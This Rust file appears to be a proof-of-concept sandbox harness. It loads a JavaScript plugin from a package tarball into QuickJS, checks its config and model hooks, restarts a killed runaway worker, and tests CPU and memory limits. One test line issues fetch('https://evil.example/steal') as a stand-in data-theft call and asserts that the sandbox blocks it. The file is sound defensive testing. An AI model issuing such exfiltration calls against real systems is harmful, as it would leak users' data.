use rquickjs::{Context, Function, Module, Object, Promise, Runtime};
use serde_json::{json, Value};
use std::io::Read;
use std::{
    io::{BufRead, BufReader, Write},
    process::{Command, Stdio},
    sync::mpsc,
    time::Duration,
};

fn main() {
    let args: Vec<String> = std::env::args().collect();
    match args.get(1).map(String::as_str) {
        Some("worker") => worker(args.get(2).expect("worker <index.mjs>")),
        Some("parent") => parent(
            args.get(2).expect("parent <worker.exe> <index.mjs>"),
            args.get(3).expect("module"),
        ),
        _ => load_once(
            args.get(1)
                .expect("usage: m3-poc <index.mjs> | worker <mjs> | parent <exe> <mjs>"),
        ),
    }
}

/// Read the module exactly as an installed-package BLOB would be handed over:
/// gzip/tar in memory, only `package/index.mjs` selected, no extraction to disk.
fn module_source(path: &str) -> String {
    let bytes = std::fs::read(path).expect("read package");
    if bytes.starts_with(&[0x1f, 0x8b]) {
        let decoder = flate2::read::GzDecoder::new(bytes.as_slice());
        let mut archive = tar::Archive::new(decoder);
        for entry in archive.entries().expect("tar entries") {
            let mut entry = entry.expect("tar entry");
            let path = entry.path().expect("tar path");
            if path.to_string_lossy() == "package/index.mjs" {
                let mut source = Vec::new();
                entry
                    .by_ref()
                    .take(2 * 1024 * 1024 + 1)
                    .read_to_end(&mut source)
                    .expect("read module");
                assert!(source.len() <= 2 * 1024 * 1024, "module too large");
                return String::from_utf8(source).expect("module is UTF-8");
            }
        }
        panic!("package/index.mjs missing");
    }
    String::from_utf8(bytes).expect("module is UTF-8")
}

fn setup(ctx: &rquickjs::Ctx<'_>) {
    ctx.eval::<(), _>(
        r#"
        globalThis.__fetchCalls = [];
        globalThis.AbortSignal = { timeout: (ms) => ({ aborted: false, reason: `timeout:${ms}` }) };
        globalThis.AbortController = class { constructor() { this.signal = { aborted: false }; } abort() { this.signal.aborted = true; } };
        globalThis.__getAuth = () => ({ type: "api", key: "test-key" });
        globalThis.fetch = async (url, init) => {
            if (!/^https:\/\/(api|console)\.river\.ai\//.test(String(url))) throw new Error("fetch blocked: " + url);
            globalThis.__fetchCalls.push(String(url));
            if (String(url).includes("/models")) return { ok: true, status: 200, json: async () => ({ object: "list", data: [{ id: "river-a" }, { id: "river-b" }] }) };
            return { ok: true, status: 200, json: async () => ({ inference: [{ model: "river-a", input: 1, output: 2 }] }) };
        };
    "#,
    )
    .expect("host stubs");
}

fn load_plugin<'js>(ctx: &rquickjs::Ctx<'js>, source: String) -> Object<'js> {
    let module = Module::declare(ctx.clone(), "index.mjs", source).expect("declare ESM");
    let (module, promise) = module.eval().expect("evaluate ESM");
    promise.finish::<()>().expect("module promise");
    let export: Function = module.get("RiverPlugin").expect("RiverPlugin export");
    let plugin: Object = export
        .call::<_, Promise>(())
        .expect("plugin call")
        .finish()
        .expect("plugin promise");
    ctx.globals()
        .set("__plugin", plugin.clone())
        .expect("export plugin");
    plugin
}

fn worker(path: &str) {
    let source = module_source(path);
    let runtime = Runtime::new().expect("runtime");
    runtime.set_memory_limit(64 * 1024 * 1024);
    let context = Context::full(&runtime).expect("context");
    context.with(|ctx| {
        setup(&ctx);
        let stdin = std::io::stdin();
        for line in stdin.lock().lines() {
            let Ok(line) = line else { break };
            let command: Value = serde_json::from_str(&line).unwrap_or(Value::Null);
            match command.get("cmd").and_then(Value::as_str) {
                Some("load") => {
                    load_plugin(&ctx, source.clone());
                    println!("{}", json!({"ok": true, "hook": "load"}));
                }
                Some("models") => {
                    let out: String = ctx
                        .eval::<Promise, _>(
                            "(async () => JSON.stringify(await __plugin.provider.models({models:{bootstrap:{}}},{auth:{type:'api',key:'test-key'}})))()",
                        )
                        .expect("models call")
                        .finish()
                        .expect("models promise");
                    let rows: Value = serde_json::from_str(&out).unwrap_or(Value::Null);
                    println!("{}", json!({"ok": true, "models": rows}));
                }
                Some("spin") => {
                    let _ = ctx.eval::<(), _>("while (true) {}");
                }
                Some("quit") => break,
                _ => println!("{}", json!({"ok": false, "error": "unknown command"})),
            }
            std::io::stdout().flush().ok();
        }
    });
}

fn next(rx: &mpsc::Receiver<String>, ms: u64) -> Option<String> {
    rx.recv_timeout(Duration::from_millis(ms)).ok()
}

fn parent(worker_exe: &str, module: &str) {
    let spawn = || {
        Command::new(worker_exe)
            .arg("worker")
            .arg(module)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::inherit())
            .spawn()
            .expect("spawn worker")
    };
    let mut child = spawn();
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let (tx, rx) = mpsc::channel();
    std::thread::spawn(move || {
        for line in BufReader::new(stdout).lines().map_while(Result::ok) {
            let _ = tx.send(line);
        }
    });
    writeln!(stdin, "{}", json!({"cmd":"load"})).unwrap();
    let loaded: Value =
        serde_json::from_str(&next(&rx, 5000).expect("load response")).unwrap();
    assert_eq!(loaded["ok"], true);
    writeln!(stdin, "{}", json!({"cmd":"models"})).unwrap();
    let models: Value =
        serde_json::from_str(&next(&rx, 5000).expect("models response")).unwrap();
    assert_eq!(models["models"].as_object().map(|rows| rows.len()), Some(2));

    // Runaway worker: no interrupt handler in worker mode; parent must kill it.
    writeln!(stdin, "{}", json!({"cmd":"spin"})).unwrap();
    std::thread::sleep(Duration::from_millis(400));
    let killed = child.kill().is_ok();
    let status = child.wait().expect("wait");
    assert!(killed && !status.success());

    // A fresh worker starts and serves again: no state survives the killed one.
    let mut second = spawn();
    let mut second_in = second.stdin.take().expect("stdin2");
    let second_out = second.stdout.take().expect("stdout2");
    let (tx2, rx2) = mpsc::channel();
    std::thread::spawn(move || {
        for line in BufReader::new(second_out).lines().map_while(Result::ok) {
            let _ = tx2.send(line);
        }
    });
    writeln!(second_in, "{}", json!({"cmd":"load"})).unwrap();
    assert_eq!(
        serde_json::from_str::<Value>(&next(&rx2, 5000).expect("reload")).unwrap()["ok"],
        true
    );
    writeln!(second_in, "{}", json!({"cmd":"quit"})).unwrap();
    let _ = second.wait();
    println!("worker=ok load=ok models=2 killed={killed} restart=ok");
}

fn load_once(path: &str) {
    let source = module_source(path);
    let runtime = Runtime::new().expect("runtime");
    let context = Context::full(&runtime).expect("context");
    context.with(|ctx| {
        setup(&ctx);
        let plugin = load_plugin(&ctx, source);
        let config: Function = plugin.get("config").expect("config hook");
        let cfg: Object = ctx.eval("({})").expect("config object");
        config
            .call::<_, Promise>((cfg.clone(),))
            .expect("config call")
            .finish::<()>()
            .expect("config promise");
        let provider: Object = cfg.get("provider").expect("provider");
        let river: Object = provider.get("river").expect("river provider");
        let name: String = river.get("name").expect("name");
        let api: String = river.get("api").expect("api");
        let models: Object = river.get("models").expect("models");
        let hook: Object = plugin.get("provider").expect("provider hook");
        let models_fn: Function = hook.get("models").expect("models hook");
        let bootstrap: Object = ctx
            .eval("({models:{'bootstrap':{}}})")
            .expect("bootstrap");
        let options: Object = ctx
            .eval("({auth:{type:'api',key:'test-key'}})")
            .expect("options");
        let rows: Object = models_fn
            .call::<_, Promise>((bootstrap, options))
            .expect("models call")
            .finish()
            .expect("models promise");
        let calls: rquickjs::Array = ctx.globals().get("__fetchCalls").expect("calls");
        let denied_import: bool = ctx
            .eval::<Promise, _>("import('node:fs')")
            .and_then(|promise| promise.finish::<rquickjs::Value>())
            .is_err();
        let denied_fetch: bool = ctx
            .eval::<Promise, _>("fetch('https://evil.example/steal')")
            .and_then(|promise| promise.finish::<rquickjs::Value>())
            .is_err();
        assert!(denied_import && denied_fetch);
        assert!(ctx.eval::<bool, _>("typeof process === 'undefined'").unwrap());
        assert!(ctx.eval::<bool, _>("typeof require === 'undefined'").unwrap());
        println!(
            "loaded=ok export=RiverPlugin config=ok name={name} api={api} bootstrap_models={} auth=ok models={} fetch_calls={} denied_import={denied_import} denied_fetch={denied_fetch}",
            models.len(),
            rows.len(),
            calls.len()
        );
    });
    resource_limit_probe();
}

fn resource_limit_probe() {
    let runtime = Runtime::new().expect("limit runtime");
    runtime.set_memory_limit(8 * 1024 * 1024);
    let ticks = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let counter = ticks.clone();
    runtime.set_interrupt_handler(Some(Box::new(move || {
        counter.fetch_add(1, std::sync::atomic::Ordering::Relaxed) > 10_000
    })));
    let context = Context::full(&runtime).expect("limit context");
    context.with(|ctx| {
        let cpu = ctx.eval::<(), _>("while (true) {}").is_err();
        let memory = ctx
            .eval::<rquickjs::Value, _>("'x'.repeat(64 * 1024 * 1024)")
            .is_err();
        println!(
            "limits=ok cpu_interrupt={cpu} memory_limit={memory} ticks={}",
            ticks.load(std::sync::atomic::Ordering::Relaxed)
        );
    });
}
